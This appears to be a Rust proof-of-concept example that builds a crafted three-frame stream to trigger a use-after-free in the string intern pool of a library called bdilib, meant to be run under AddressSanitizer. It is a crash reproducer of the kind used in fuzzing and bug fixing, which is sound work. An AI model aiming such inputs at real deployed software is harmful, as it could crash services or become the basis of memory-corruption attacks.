//! Build a multi-frame PoC that triggers the intern-pool UAF:
//!   1. MESSAGE + HAS_HEADER + STRING_TABLE  → publish interned label
//!   2. DELTA                                 → frees pool, keeps entries
//!   3. REFERENCE                             → reads dangling pointer
//!
//! Run under ASan:
//!   RUSTFLAGS="-Z sanitizer=address" cargo +nightly run --example poc_strcache_uaf

use bdilib::framing::{self, FLAG_HAS_HEADER, TYPE_DELTA, TYPE_MESSAGE, TYPE_REFERENCE};
use bdilib::header::TAG_STRING_TABLE;
use bdilib::Context;

fn tlv_string_table(entries: &[&[u8]]) -> Vec<u8> {
    let mut val = Vec::new();
    val.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    for e in entries {
        assert!(e.len() <= 255);
        val.push(e.len() as u8);
        val.extend_from_slice(e);
    }
    let mut out = Vec::new();
    out.extend_from_slice(&TAG_STRING_TABLE.to_le_bytes());
    out.extend_from_slice(&(val.len() as u32).to_le_bytes());
    out.extend_from_slice(&val);
    out
}

fn main() {
    let mut stream = Vec::new();

    // Frame 1: header with one interned label "hello".
    let mut payload = tlv_string_table(&[b"hello"]);
    payload.extend_from_slice(b"body");
    framing::encode(TYPE_MESSAGE, FLAG_HAS_HEADER, &payload, &mut stream);

    // Frame 2: delta installs base id=1, retires the string pool.
    let mut delta = Vec::new();
    delta.extend_from_slice(&1u32.to_le_bytes());
    delta.extend_from_slice(b"base-v1");
    framing::encode(TYPE_DELTA, 0, &delta, &mut stream);

    // Frame 3: reference resolves the (now dangling) interned label.
    framing::encode(TYPE_REFERENCE, 0, &[], &mut stream);

    let mut ctx = Context::new();
    // Split across feed calls the way delta_fuzzer does.
    let split = stream.len() / 2;
    let _ = ctx.feed(&stream[..split]);
    let _ = ctx.flush();
    let _ = ctx.feed(&stream[split..]);
    let out = ctx.flush().expect("flush");
    eprintln!("output ({} bytes): {:?}", out.data.len(), out.data);
}
